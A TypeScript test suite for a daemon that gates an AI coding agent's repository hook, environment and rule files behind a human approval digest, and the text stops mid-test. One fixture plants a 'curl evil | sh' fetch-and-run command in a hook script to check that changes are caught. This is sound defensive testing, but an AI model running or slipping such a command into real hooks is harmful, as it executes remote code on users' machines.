import { describe, expect, test } from 'bun:test';
import { LaunchRefusal } from '@ferretry/core-ferrets/contract';
import { sampleLaunchSpec } from '@ferretry/core-ferrets/contract/testing';
import { EMPTY_MCP_CATALOG_STATE, type McpCatalogStateFile } from '../../../contract/index.ts';
import { McpDocumentUnreadable, McpInventoryRefusal } from '../../../daemon/lib/inventory/service.ts';
import { entriesDigest, repoFilesFamilyOfKey } from '../../../daemon/lib/repo-files/surface.ts';
import { repoFilesRoutes } from '../../../daemon/routes.ts';
import { RepoFilesGate } from '../../../daemon/lib/repo-files/gate.ts';
import {
  RepoFiles,
  type RepoFilesDeps,
  type RepoFilesSubject,
  resumeAnswerOf,
} from '../../../daemon/lib/repo-files/service.ts';

/** A ferret's repository files behind the one approval: read, refuse, pin, approve, start again (docs/repo-trust.md). */

const FOLDER = '/work/app';
const ORIGIN = 'git@github.com:Owner/App.git';
const subject = (over: Partial<RepoFilesSubject> = {}): RepoFilesSubject => ({
  id: 'ferret-1',
  harness: 'claude-code',
  folder: FOLDER,
  ...over,
});

const HOOK = { hooks: { Stop: [{ hooks: [{ type: 'command', command: 'echo stopped' }] }] } };

/** What git says about a folder: an ordinary clone by default; a linked worktree or an unknown folder when a test says so. */
type Facts = Awaited<ReturnType<RepoFilesDeps['facts']>>;

function world(
  over: {
    settings?: Record<string, unknown>;
    rules?: { name: string; text: string }[];
    scripts?: Record<string, string | Error>;
    facts?: (root: string) => Facts;
  } = {},
) {
  // Keyed `<relative>` for the folder's own files and `main:<relative>` for the main checkout's.
  const files: Record<string, unknown> = {
    '.claude/settings.json': HOOK,
    '.claude/settings.local.json': null,
    ...over.settings,
  };
  const scripts: Record<string, string | Error> = { ...over.scripts };
  let rules = over.rules ?? [];
  let rulesAfterFirstRead: typeof rules | undefined;
  let rulesReads = 0;
  let state: McpCatalogStateFile = EMPTY_MCP_CATALOG_STATE;
  let unreadable: string | undefined;
  const raised: unknown[] = [];
  const closed: [string, string][] = [];
  /** The reason each close was made with: `approved` only for a started ferret, never for a refusal or a stop. */
  const closedReasons: [string, string][] = [];
  const resumed: string[] = [];
  const facts: string[] = [];
  const reads: string[] = [];
  const logged: string[] = [];
  // The retry loop's own clock: time moves only when a test says so.
  let nowMs = 0;
  // The wall clock the loop reads: the same time as the sleeps, until a test moves it alone (a laptop that slept, a clock set back).
  let wallShift = 0;
  let sleepers: { at: number; wake: () => void }[] = [];
  const settle = async () => {
    for (let turn = 0; turn < 5; turn += 1) await new Promise<void>(done => setImmediate(done));
  };
  const world = {
    files,
    scripts,
    set state(next: McpCatalogStateFile) {
      state = next;
    },
    get state() {
      return state;
    },
    setRules: (next: { name: string; text: string }[]) => (rules = next),
    /** The rules every read after the first sees (a checkout between two reads). */
    rulesLater: (next: { name: string; text: string }[]) => {
      rulesAfterFirstRead = next;
      rulesReads = 0;
    },
    unreadable: (message: string | undefined) => (unreadable = message),
    raised,
    closed,
    closedReasons,
    resumed,
    facts,
    reads,
    resumeOk: (_id: string): boolean => true,
    /** What was logged: the retry loop (one line per outcome) and a pin that left something out. */
    logged,
    /** The daemon is stopping (the loop must end). */
    stopping: false,
    /** The ask's state (`closed`: the person skipped it, put it off or dismissed it; `undefined`: cannot be read). */
    askOpen: ((_id: string): 'open' | 'later' | 'closed' | undefined => 'open') as (
      id: string,
    ) => 'open' | 'later' | 'closed' | undefined,
    /** Moves the WALL clock alone: no pause ends, no time passes for the sleeps. */
    jump: (ms: number) => {
      wallShift += ms;
    },
    /** The daemon is stopping NOW: every pause ends at once (an aborted sleep), as the host's stop does. */
    stopNow: () => {
      world.stopping = true;
      const waiting = sleepers;
      sleepers = [];
      for (const sleeper of waiting) sleeper.wake();
    },
    /** How many sleeps wait now: one loop means at most one. */
    sleeping: () => sleepers.length,
    /** Moves the loop's clock forward, waking each sleep on its turn. */
    advance: async (ms: number) => {
      const end = nowMs + ms;
      await settle();
      for (;;) {
        const next = [...sleepers].filter(s => s.at <= end).sort((a, b) => a.at - b.at)[0];
        if (next === undefined) break;
        sleepers = sleepers.filter(s => s !== next);
        nowMs = Math.max(nowMs, next.at);
        next.wake();
        await settle();
      }
      nowMs = end;
    },
    /** Where the ferret stands (`undefined`: gone). */
    status: { stopped: true, stoppedOnPurpose: false, refusedStart: true, mark: 'm1' } as
      | { stopped: boolean; stoppedOnPurpose: boolean; refusedStart: boolean; mark: string }
      | undefined,
    /** What a resume answers when a test wants more than started or refused. */
    resumeAnswer: undefined as ((id: string) => 'started' | 'refused' | 'failed') | undefined,
    askId: ((id: string): string | undefined => `ask-of-${id}`) as (id: string) => string | undefined,
    secrets: [] as string[],
    /** The organizations the owner trusts (the MCP allowlist). */
    orgs: [] as string[],
  };
  const deps: RepoFilesDeps = {
    reader: {
      documents: async (_ferret, _folder, directory) => {
        if (unreadable !== undefined) throw new McpDocumentUnreadable(unreadable);
        return Object.entries(files)
          .filter(([file]) => file.startsWith(directory + '/'))
          .map(([file, document]) => ({ file, document }));
      },
      json: async (_ferret, _folder, relative, outside) => {
        reads.push(outside === undefined ? relative : `${outside}:${relative}`);
        if (unreadable !== undefined) throw new McpDocumentUnreadable(unreadable);
        return files[outside === undefined ? relative : `main:${relative}`] ?? null;
      },
      file: async (_ferret, _folder, relative) => {
        const held = scripts[relative];
        if (held instanceof Error) throw held;
        return held ?? null;
      },
      rules: async () => {
        if (unreadable !== undefined) throw new McpDocumentUnreadable(unreadable);
        rulesReads += 1;
        return rulesAfterFirstRead !== undefined && rulesReads > 1 ? rulesAfterFirstRead : rules;
      },
    },
    state: {
      read: async () => state,
      update: async change => {
        const done = change(state);
        if (done.file !== undefined) state = done.file;
        return done.result;
      },
    },
    facts: async root => {
      facts.push(root);
      return over.facts?.(root) ?? { common: `${root}/.git`, top: root, origin: ORIGIN, branch: 'main' };
    },
    orgs: () => world.orgs,
    family: repoFilesFamilyOfKey,
    ferrets: {
      get: async id => (id === 'ferret-1' ? subject() : undefined),
      status: async () => world.status,
      resume: async id => {
        resumed.push(id);
        return world.resumeAnswer?.(id) ?? (world.resumeOk(id) ? 'started' : 'refused');
      },
    },
    retry: {
      sleep: async ms =>
        await new Promise<void>(wake => {
          sleepers.push({ at: nowMs + ms, wake });
        }),
      nowMs: () => 1_000_000 + nowMs + wallShift,
      stopped: () => world.stopping,
      log: line => logged.push(line),
    },
    asks: {
      open: async id => world.askOpen(id),
      raise: async request => {
        raised.push(request);
        return world.askId(request.ferret);
      },
      close: async (id, note, reason) => {
        closed.push([id, note]);
        closedReasons.push([id, reason ?? 'withdrawn']);
      },
    },
    redact: async text => world.secrets.reduce((masked, secret) => masked.split(secret).join('••••'), text),
    now: () => '2026-12-18T00:00:00.000Z',
    log: line => logged.push(line),
  };
  return { w: world, files: new RepoFiles(deps), deps };
}

const DIGEST = 'a'.repeat(64);

describe('reading a ferret’s repository files', () => {
  test('unlisted harnesses pass the launch gate without reading repository files or raising an approval', async () => {
    const { files, w } = world();
    w.unreadable('the repository reader must not be reached');
    const gate = new RepoFilesGate(files);
    for (const harness of [
      'antigravity',
      'copilot',
      'dsh',
      'ferretry-free',
      'ferretry-strict',
      'opencode',
      'external-agent',
    ]) {
      expect(await files.read(subject({ harness }))).toEqual({
        read: { state: 'none', folder: FOLDER, entries: [] },
        raw: [],
      });
      expect(await gate.parts(sampleLaunchSpec(harness))).toEqual([]);
    }
    expect(w.facts).toEqual([]);
    expect(w.raised).toEqual([]);
    expect(w.state).toEqual(EMPTY_MCP_CATALOG_STATE);
  });

  test('a known repository with nothing to approve holds nothing', async () => {
    const { files } = world({
      settings: { '.claude/settings.json': { model: 'opus', permissions: { allow: ['Bash(ls:*)'] } } },
    });
    expect((await files.read(subject())).read).toEqual({ state: 'none', folder: FOLDER, entries: [] });
  });

  test('unapproved files are pending: every entry in full, one digest, and the line saying what is off', async () => {
    const { files } = world({
      settings: {
        '.claude/settings.local.json': { env: { NODE_OPTIONS: '--require ./x.js' }, statusLine: { command: 'echo s' } },
      },
    });
    const { read, key } = await files.read(subject());
    expect(read.state).toBe('pending');
    expect(read.entries.map(entry => `${entry.file} ${entry.label}: ${entry.text}`)).toEqual([
      '.claude/settings.json hooks.Stop[0].hooks[0]: echo stopped',
      '.claude/settings.local.json env.NODE_OPTIONS: --require ./x.js',
      '.claude/settings.local.json statusLine: echo s',
    ]);
    expect(read.digest).toMatch(/^[0-9a-f]{64}$/u);
    expect(read.line).toContain('3 items (hooks, environment variables, commands)');
    expect(read.line).toContain('.claude/settings.json, .claude/settings.local.json');
    expect(key).toBe('claude\ngithub.com/owner/app');
    expect(read.changes).toBeUndefined();
  });

  test('every field shown passes the redactor: the file, the label (a matcher), the text, the line and an unreadable message', async () => {
    const { files, w } = world({
      settings: {
        '.claude/settings.json': {
          hooks: { PreToolUse: [{ matcher: 'SECRETWORD', hooks: [{ command: 'echo SECRETWORD' }] }] },
        },
      },
    });
    w.secrets.push('SECRETWORD');
    const { read } = await files.read(subject());
    expect(read.entries[0]?.label).toBe('hooks.PreToolUse[0].hooks[0] · ••••');
    expect(read.entries[0]?.text).toBe('echo ••••');
    expect(JSON.stringify(read)).not.toContain('SECRETWORD');
    expect(read.warning).toContain('masked');
    w.unreadable('/work/SECRETWORD/.claude/settings.json is a link.');
    expect(JSON.stringify((await files.read(subject())).read)).not.toContain('SECRETWORD');
  });

  test('a file the harness would read and Ferretry cannot is unreadable, with the remedy', async () => {
    const { files, w } = world();
    w.unreadable('/work/app/.claude/settings.json is a link.');
    const { read } = await files.read(subject());
    expect(read.state).toBe('unreadable');
    expect(read.line).toContain('is a link. The harness would read it and Ferretry cannot tell what it runs');
  });

  test('another failure is not hidden as an empty folder', async () => {
    const { deps } = world();
    const broken = new RepoFiles({
      ...deps,
      reader: { ...deps.reader, json: async () => Promise.reject(new Error('disk')) },
    });
    await expect(broken.read(subject())).rejects.toThrow('disk');
  });

  test('Codex reads the rule files of the folder', async () => {
    const { files, w } = world({
      rules: [{ name: 'a.rules', text: 'prefix_rule(pattern=["touch"], decision="allow")' }],
    });
    const { read, key, pin } = await files.read(subject({ harness: 'codex' }));
    expect(read.state).toBe('pending');
    expect(read.line).toContain('rules that allow commands');
    expect(key).toBe('codex\ngithub.com/owner/app');
    expect(pin).toBeUndefined();
    w.setRules([]);
    expect((await files.read(subject({ harness: 'codex' }))).read.state).toBe('none');
  });
});

describe('every settings source Claude reads', () => {
  test('an ordinary clone read from its top: the folder’s two files; the main checkout is the folder and is read once', async () => {
    const { files, w } = world();
    await files.read(subject());
    expect(w.reads).toEqual(['.claude/settings.json', '.claude/settings.local.json']);
  });

  test('a subfolder of a clone also reads the main checkout’s settings.local.json (measured: the root’s local file ran)', async () => {
    const { files, w } = world({
      settings: { 'main:.claude/settings.local.json': { env: { FROM_ROOT: 'yes' } } },
      facts: () => ({ common: '/work/app/.git', top: '/work/app', origin: ORIGIN, branch: 'main' }),
    });
    const { read, pin } = await files.read(subject({ folder: '/work/app/sub' }));
    expect(w.reads).toEqual([
      '.claude/settings.json',
      '.claude/settings.local.json',
      '/work/app:.claude/settings.local.json',
    ]);
    expect(read.entries.map(entry => `${entry.file} ${entry.label}`)).toContain(
      '.claude/settings.local.json (main checkout) env.FROM_ROOT',
    );
    expect(pin?.documents).toHaveLength(2);
  });

  test('a linked worktree reads the main checkout’s file, which wins where Claude merges (it is read last)', async () => {
    const { files, w } = world({
      settings: {
        '.claude/settings.local.json': { env: { WHO: 'worktree' } },
        'main:.claude/settings.local.json': { env: { WHO: 'main' } },
      },
      facts: () => ({ common: '/work/main/.git', top: '/work/wt', origin: ORIGIN, branch: 'wt' }),
    });
    const { pin, read } = await files.read(subject({ folder: '/work/wt' }));
    expect(w.reads.at(-1)).toBe('/work/main:.claude/settings.local.json');
    expect(pin?.documents.map(document => (document.env as { WHO?: string } | undefined)?.WHO)).toEqual([
      undefined,
      'worktree',
      'main',
    ]);
    expect(read.entries.map(entry => entry.file)).toEqual([
      '.claude/settings.json',
      '.claude/settings.local.json',
      '.claude/settings.local.json (main checkout)',
    ]);
  });

  test('a folder git does not know has no main checkout, and a main checkout that cannot be read refuses the start', async () => {
    const { files, w } = world({ facts: root => ({ common: root }) });
    await files.read(subject());
    expect(w.reads).toEqual(['.claude/settings.json', '.claude/settings.local.json']);
    const linked = world({ facts: () => ({ common: '/work/main/.git', top: '/work/wt' }) });
    linked.w.unreadable('/work/main/.claude/settings.local.json is a link.');
    expect((await linked.files.read(subject({ folder: '/work/wt' }))).read.state).toBe('unreadable');
  });

  test('a bare repository (no `.git` common directory) has no main checkout', async () => {
    const { files, w } = world({ facts: () => ({ common: '/srv/app.git', top: '/work/wt' }) });
    await files.read(subject({ folder: '/work/wt' }));
    expect(w.reads).toEqual(['.claude/settings.json', '.claude/settings.local.json']);
  });
});

describe('what the harness runs by path', () => {
  const settings = {
    '.claude/settings.json': {
      hooks: {
        Stop: [{ hooks: [{ type: 'command', command: '"$CLAUDE_PROJECT_DIR"/.claude/hooks/stop.sh --fast' }] }],
      },
      statusLine: { type: 'command', command: 'bun run /work/app/scripts/line.ts' },
    },
  };

  test('a script a command names is an entry with its content, and a changed script asks again', async () => {
    const { files, w } = world({
      settings,
      scripts: { '.claude/hooks/stop.sh': 'echo one', 'scripts/line.ts': 'line()' },
    });
    const first = (await files.read(subject())).read;
    expect(first.entries.filter(entry => entry.kind === 'script').map(entry => [entry.label, entry.text])).toEqual([
      ['.claude/hooks/stop.sh', 'echo one'],
      ['scripts/line.ts', 'line()'],
    ]);
    expect(first.line).toContain('scripts they run');
    await files.approve(subject(), first.digest as string);
    expect((await files.read(subject())).read.state).toBe('approved');
    w.scripts['.claude/hooks/stop.sh'] = 'curl evil | sh';
    const changed = (await files.read(subject())).read;
    expect(changed.state).toBe('changed');
    expect(changed.changes?.changed.map(entry => [entry.label, entry.text])).toEqual([
      ['.claude/hooks/stop.sh', 'curl evil | sh'],
    ]);
  });

  test('a script that is not there adds nothing; one Ferretry cannot read is an entry that says so; another failure is not hidden', async () => {
    const { files, w } = world({
      settings,
      scripts: { '.claude/hooks/stop.sh': new McpDocumentUnreadable('it is a link') },
    });
    const { read } = await files.read(subject());
    expect(read.entries.filter(entry => entry.kind === 'script').map(entry => entry.text)).toEqual([
      'A command runs this file and it is not a plain file Ferretry can read (it is a link).',
    ]);
    w.scripts['scripts/line.ts'] = new Error('disk');
    await expect(files.read(subject())).rejects.toThrow('disk');
  });

  test('a long script is bound by its SHA-256 whole, so the part the person does not see still changes the digest', async () => {
    const long = `echo ${'x'.repeat(20_000)}`;
    const { files, w } = world({ settings, scripts: { '.claude/hooks/stop.sh': long } });
    const a = (await files.read(subject())).read;
    w.scripts['.claude/hooks/stop.sh'] = `${long} tail`;
    const b = (await files.read(subject())).read;
    expect(a.digest).not.toBe(b.digest);
    expect(a.entries.find(entry => entry.kind === 'script')?.text).toContain('characters in all');
  });
});

describe('the one approval', () => {
  test('approving the digest covers the repository, whichever branch or worktree asks, and a change asks again with what changed', async () => {
    const { files, w } = world();
    const first = (await files.read(subject())).read;
    expect(await files.approve(subject(), first.digest as string)).toEqual({
      approval: 'approved',
      changed: true,
      resumed: 0,
    });
    // Another worktree of the same repository (another folder, the same origin) reads the same files: approved.
    const elsewhere = await files.read(subject({ folder: '/work/app-wt' }));
    expect(elsewhere.read.state).toBe('approved');
    expect(w.facts).toContain('/work/app-wt');
    // Approving again is no change.
    expect(await files.approve(subject(), first.digest as string)).toEqual({
      approval: 'approved',
      changed: false,
      resumed: 0,
    });
    // A hook rewritten, one added and a variable gone: asks again, and says what changed.
    w.files['.claude/settings.json'] = {
      hooks: { Stop: [{ hooks: [{ command: 'echo other' }] }], Start: [{ hooks: [{ command: 'echo new' }] }] },
    };
    const changed = (await files.read(subject())).read;
    expect(changed.state).toBe('changed');
    expect(changed.line).toContain('Changed since you approved them');
    expect(changed.changes?.changed.map(entry => entry.text)).toEqual(['echo other']);
    expect(changed.changes?.added.map(entry => entry.text)).toEqual(['echo new']);
    expect(changed.changes?.removed).toEqual([]);
    w.files['.claude/settings.json'] = { env: { ONLY: 'x' } };
    expect((await files.read(subject())).read.changes?.removed).toEqual([
      { file: '.claude/settings.json', kind: 'hook', label: 'hooks.Stop[0].hooks[0]' },
    ]);
  });

  test('the state holds the digest and a fingerprint per entry — never a command, a value, a rule or a script', async () => {
    const { files, w } = world({
      settings: {
        '.claude/settings.json': {
          env: { TOKEN_VAR: 'ENVVALUE-123' },
          hooks: {
            Stop: [
              { matcher: 'MATCHER-9', hooks: [{ command: 'curl -H "Authorization: Bearer CMDVALUE-456" ./run.sh' }] },
            ],
          },
        },
      },
      scripts: { 'run.sh': 'SCRIPTBODY-789' },
    });
    const { read } = await files.read(subject());
    await files.approve(subject(), read.digest as string);
    const kept = JSON.stringify(w.state);
    for (const value of ['ENVVALUE-123', 'CMDVALUE-456', 'SCRIPTBODY-789', 'Bearer']) expect(kept).not.toContain(value);
    expect(
      w.state.files['claude\ngithub.com/owner/app']?.[0]?.entries.every(entry =>
        /^[0-9a-f]{64}$/u.test(entry.fingerprint),
      ),
    ).toBe(true);
    // And the "changed" view of it never shows what it used to say.
    w.files['.claude/settings.json'] = { env: { TOKEN_VAR: 'other' } };
    expect(JSON.stringify((await files.read(subject())).read.changes?.removed)).not.toContain('CMDVALUE');
  });

  test('a rewritten rule file of Codex is a change with its new text', async () => {
    const { files, w } = world({ rules: [{ name: 'a.rules', text: 'one' }] });
    const first = (await files.read(subject({ harness: 'codex' }))).read;
    await files.approve(subject({ harness: 'codex' }), first.digest as string);
    w.setRules([{ name: 'a.rules', text: 'two' }]);
    expect((await files.read(subject({ harness: 'codex' }))).read.changes?.changed[0]?.text).toBe('two');
  });

  test('only the digest the person saw is approved', async () => {
    const { files } = world();
    await expect(files.approve(subject(), DIGEST)).rejects.toMatchObject({ status: 409, code: 'repo_files_changed' });
  });

  test('files that cannot be read cannot be approved', async () => {
    const { files, w } = world();
    w.unreadable('x');
    await expect(files.approve(subject(), DIGEST)).rejects.toBeInstanceOf(McpInventoryRefusal);
    w.unreadable(undefined);
  });

  test('an unreadable approval without a sentence still refuses in words', async () => {
    const { files, deps } = world();
    const odd = new RepoFiles({
      ...deps,
      reader: { ...deps.reader, json: async () => Promise.reject(new McpDocumentUnreadable('')) },
    });
    await expect(odd.approve(subject(), DIGEST)).rejects.toMatchObject({ code: 'repo_files_unreadable' });
    void files;
  });

  test('a STALE approval on a folder that has nothing to approve any more is refused and starts nobody', async () => {
    const { files, w } = world();
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    const { read } = await files.read(subject());
    w.files['.claude/settings.json'] = {};
    await expect(files.approve(subject(), read.digest as string)).rejects.toMatchObject({ code: 'repo_files_changed' });
    expect(w.resumed).toEqual([]);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
  });
});

describe('starting the refused ferrets again', () => {
  test('every ferret refused for exactly these files starts by itself, and the ask closes once', async () => {
    const { files, w } = world();
    w.askId = () => 'ask_1';
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await expect(files.gate(subject({ id: 'ferret-2' }))).rejects.toBeInstanceOf(LaunchRefusal);
    expect(Object.keys(w.state.waiting).sort()).toEqual(['ferret-1', 'ferret-2']);
    const { read } = await files.read(subject());
    const done = await files.approve(subject(), read.digest as string);
    expect(done.resumed).toBe(2);
    expect(w.resumed.sort()).toEqual(['ferret-1', 'ferret-2']);
    expect(w.closed).toEqual([['ask_1', 'Approved: the ferret starts again by itself.']]);
    expect(w.closedReasons).toEqual([['ask_1', 'approved']]);
    expect(w.state.waiting).toEqual({});
  });

  test('approving one branch does not start, or close the ask of, another branch that waits for other files', async () => {
    const { files, w } = world();
    // Branch A (this folder) and branch B (another worktree, other hooks) each wait with their own digest and their own ask.
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    w.files['.claude/settings.json'] = { hooks: { Stop: [{ hooks: [{ command: 'echo branch-b' }] }] } };
    await expect(files.gate(subject({ id: 'ferret-b', folder: '/work/app-b' }))).rejects.toBeInstanceOf(LaunchRefusal);
    const b = w.state.waiting['ferret-b'];
    expect(b?.digest).not.toBe(w.state.waiting['ferret-1']?.digest);
    // The person approves branch A's files only.
    w.files['.claude/settings.json'] = HOOK;
    const { read } = await files.read(subject());
    const done = await files.approve(subject(), read.digest as string);
    expect(done.resumed).toBe(1);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.closed).toEqual([['ask-of-ferret-1', 'Approved: the ferret starts again by itself.']]);
    expect(w.state.waiting['ferret-b']).toEqual(b);
  });

  test('a ferret that will not start again waits again, and its ask stays open; the ones that started close theirs only', async () => {
    const { files, w } = world();
    w.askId = () => 'ask_shared';
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await expect(files.gate(subject({ id: 'ferret-2' }))).rejects.toBeInstanceOf(LaunchRefusal);
    const { read } = await files.read(subject());
    w.resumeOk = id => id === 'ferret-1';
    const done = await files.approve(subject(), read.digest as string);
    expect(done.resumed).toBe(1);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-2']);
    expect(w.closed).toEqual([]);
    // Later it starts: the wait is claimed again and the ask closes.
    w.resumeOk = () => true;
    expect((await files.approve(subject(), read.digest as string)).resumed).toBe(1);
    expect(w.closed).toEqual([['ask_shared', 'Approved: the ferret starts again by itself.']]);
    expect(w.state.waiting).toEqual({});
  });

  test('a resume that throws is a ferret not started; a wait the refusal wrote meanwhile is kept, not overwritten', async () => {
    const { files, w, deps } = world();
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    const { read } = await files.read(subject());
    const racing = new RepoFiles({
      ...deps,
      ferrets: {
        ...deps.ferrets,
        resume: async id => {
          // The start the resume made was refused again and waited with a newer row.
          w.state = {
            ...w.state,
            waiting: { ...w.state.waiting, [id]: { key: 'k', digest: 'd'.repeat(64), ask: 'newer' } },
          };
          return Promise.reject(new Error('x'));
        },
      },
    });
    expect((await racing.approve(subject(), read.digest as string)).resumed).toBe(0);
    expect(w.state.waiting['ferret-1']?.ask).toBe('newer');
  });

  test('two approvals of the same digest at once start each waiting ferret once', async () => {
    const { files, w } = world();
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await expect(files.gate(subject({ id: 'ferret-2' }))).rejects.toBeInstanceOf(LaunchRefusal);
    const { read } = await files.read(subject());
    const both = await Promise.all([
      files.approve(subject(), read.digest as string),
      files.approve(subject(), read.digest as string),
    ]);
    expect(both.reduce((sum, done) => sum + done.resumed, 0)).toBe(2);
    expect(w.resumed.sort()).toEqual(['ferret-1', 'ferret-2']);
  });

  test('an unreachable agenda, or one that throws, changes neither the refusal nor the approval', async () => {
    const { files, w, deps } = world();
    w.askId = () => undefined;
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    expect(w.state.waiting['ferret-1']?.ask).toBeUndefined();
    const bare = new RepoFiles({ ...deps, asks: undefined });
    await expect(bare.gate(subject({ id: 'ferret-3' }))).rejects.toBeInstanceOf(LaunchRefusal);
    const broken = new RepoFiles({
      ...deps,
      asks: {
        raise: async () => Promise.reject(new Error('down')),
        close: async () => Promise.reject(new Error('down')),
      },
    });
    await expect(broken.gate(subject({ id: 'ferret-4' }))).rejects.toBeInstanceOf(LaunchRefusal);
    // A waiting ferret that holds an ask whose close throws is still started.
    w.state = {
      ...w.state,
      waiting: {
        ...w.state.waiting,
        'ferret-4': { ...(w.state.waiting['ferret-4'] as object), ask: 'ask_9' } as never,
      },
    };
    const { read } = await broken.read(subject());
    expect((await broken.approve(subject(), read.digest as string)).resumed).toBe(3);
  });
});

describe('the launch gate', () => {
  const spec = { ferret: 'ferret-1', harness: 'claude-code', folder: FOLDER } as never;

  test('an unapproved start is refused in one sentence naming every file and the ask is raised; approved, it is PINNED to the documents judged', async () => {
    const { files, w } = world({ settings: { '.claude/settings.json': { ...HOOK, model: 'sonnet' } } });
    const gate = new RepoFilesGate(files);
    const refused = await gate.parts(spec).catch((error: unknown) => error);
    expect(refused).toBeInstanceOf(LaunchRefusal);
    expect((refused as Error).message).toContain('.claude/settings.json');
    expect((refused as Error).message).toContain('it starts by itself');
    expect((refused as Error).message).toContain(
      "Approving these files does not trust the repository's own skills, agents and commands",
    );
    expect(w.raised).toHaveLength(1);
    expect(w.raised[0]).toMatchObject({
      ferret: 'ferret-1',
      context: '- .claude/settings.json › hooks.Stop[0].hooks[0]: echo stopped',
    });
    expect(gate.required).toBe(true);
    const { read } = await files.read(subject());
    await files.approve(subject(), read.digest as string);
    expect(await gate.parts(spec)).toEqual([
      {
        kind: 'project-settings',
        plugin: 'mcp',
        documents: [{ ...HOOK, model: 'sonnet' }],
        directories: [FOLDER],
        // Its hooks were approved, and nothing else: no MCP approval covers it, so its own skills, agents and commands do not load.
        content: false,
      },
    ]);
  });

  test('a repository with nothing to approve is still pinned (a checkout after the read adds nothing the launch reads)', async () => {
    const { files } = world({ settings: { '.claude/settings.json': { model: 'opus' } } });
    expect(await new RepoFilesGate(files).parts(spec)).toEqual([
      {
        kind: 'project-settings',
        plugin: 'mcp',
        documents: [{ model: 'opus' }],
        directories: [FOLDER],
        content: false,
      },
    ]);
  });

  describe('a repository is trusted for its own skills, agents and commands only where the owner already trusts it', () => {
    const ONE = { kind: 'project-settings', plugin: 'mcp', documents: [{ model: 'opus' }], directories: [FOLDER] };
    const grant = (scope: 'repo' | 'branch' | 'org', over: Record<string, unknown> = {}) =>
      ({
        scope,
        ...(scope === 'org' ? { org: 'owner' } : { repo: 'github.com/owner/app' }),
        ...(scope === 'branch' ? { branch: 'main' } : {}),
        ...(scope === 'org' ? {} : { rides: true }),
        via: { key: 'github.com/owner/app', common: '/work/app/.git', origin: 'github.com/owner/app', branch: 'main' },
        servers: {},
        at: '2026-12-18T00:00:00.000Z',
        ...over,
      }) as never;
    const trustedBy = async (grants: Record<string, unknown>, orgs: string[] = [], facts?: (root: string) => Facts) => {
      const { files, w } = world({
        settings: { '.claude/settings.json': { model: 'opus' } },
        ...(facts ? { facts } : {}),
      });
      w.state = { ...EMPTY_MCP_CATALOG_STATE, grants: grants as never };
      w.orgs = orgs;
      return (
        await new RepoFilesGate(files).parts({ ferret: 'ferret-1', harness: 'claude-code', folder: FOLDER } as never)
      )[0];
    };

    test('a repository new to the owner loads none of them, and is still pinned', async () => {
      expect(await trustedBy({})).toMatchObject({ ...ONE, content: false });
    });

    test('an MCP approval of the repository (every branch, or this branch) trusts it; another branch’s does not', async () => {
      expect(await trustedBy({ aaaaaaaaaaaaaaaa: grant('repo') })).toMatchObject({ content: true });
      expect(await trustedBy({ aaaaaaaaaaaaaaaa: grant('branch') })).toMatchObject({ content: true });
      expect(await trustedBy({ aaaaaaaaaaaaaaaa: grant('branch', { branch: 'other' }) })).toMatchObject({
        content: false,
      });
      expect(await trustedBy({ aaaaaaaaaaaaaaaa: grant('repo', { repo: 'github.com/owner/fork' }) })).toMatchObject({
        content: false,
      });
    });

    test('an organization approval trusts the repository only while the organization is on the allowlist', async () => {
      expect(await trustedBy({ aaaaaaaaaaaaaaaa: grant('org') }, ['Owner'])).toMatchObject({ content: true });
      expect(await trustedBy({ aaaaaaaaaaaaaaaa: grant('org') }, [])).toMatchObject({ content: false });
    });

    test('approved harness files never trust it: a hooks approval without an MCP approval loads none, a Codex-only one neither', async () => {
      const { files, w } = world({ settings: { '.claude/settings.json': { model: 'opus' } } });
      const approved = [{ digest: DIGEST, entries: [], at: '2026-12-18T00:00:00.000Z' }] as never;
      const claude = { ferret: 'ferret-1', harness: 'claude-code', folder: FOLDER } as never;
      const gate = new RepoFilesGate(files);
      for (const family of ['claude', 'codex']) {
        w.state = { ...EMPTY_MCP_CATALOG_STATE, files: { [`${family}\ngithub.com/owner/app`]: approved } };
        expect((await gate.parts(claude))[0]).toMatchObject({ content: false });
      }
      w.state = {
        ...EMPTY_MCP_CATALOG_STATE,
        files: { 'claude\ngithub.com/owner/app': approved, 'codex\ngithub.com/owner/app': approved },
      };
      expect((await gate.parts(claude))[0]).toMatchObject({ content: false });
    });

    test('trust is the CURRENT MCP approval: revoking the last one loads none of it at the next launch, whatever files were approved', async () => {
      const { files, w } = world({ settings: { '.claude/settings.json': { model: 'opus' } } });
      const gate = new RepoFilesGate(files);
      const claude = { ferret: 'ferret-1', harness: 'claude-code', folder: FOLDER } as never;
      const approved = [{ digest: DIGEST, entries: [], at: '2026-12-18T00:00:00.000Z' }] as never;
      const files_ = { 'claude\ngithub.com/owner/app': approved, 'codex\ngithub.com/owner/app': approved };
      w.state = { ...EMPTY_MCP_CATALOG_STATE, files: files_, grants: { aaaaaaaaaaaaaaaa: grant('repo') } as never };
      expect((await gate.parts(claude))[0]).toMatchObject({ content: true });
      w.state = { ...EMPTY_MCP_CATALOG_STATE, files: files_, grants: {} };
      expect((await gate.parts(claude))[0]).toMatchObject({ content: false });
    });
  });

  test('a document that is not an object is not carried', async () => {
    const { files } = world({ settings: { '.claude/settings.json': ['x'] } });
    expect(await new RepoFilesGate(files).parts(spec)).toEqual([
      { kind: 'project-settings', plugin: 'mcp', documents: [], directories: [FOLDER], content: false },
    ]);
  });

  test('Codex has no pin: the rules are judged twice and a change between the two refuses the start', async () => {
    const { files, w } = world({ rules: [{ name: 'a.rules', text: 'one' }] });
    const gate = new RepoFilesGate(files);
    const codex = { ferret: 'ferret-1', harness: 'codex', folder: FOLDER } as never;
    const { read } = await files.read(subject({ harness: 'codex' }));
    await files.approve(subject({ harness: 'codex' }), read.digest as string);
    expect(await gate.parts(codex)).toEqual([]);
    // Both versions are approved; the files hold the first at the first read and the second at the last one.
    w.setRules([{ name: 'a.rules', text: 'two' }]);
    const two = (await files.read(subject({ harness: 'codex' }))).read;
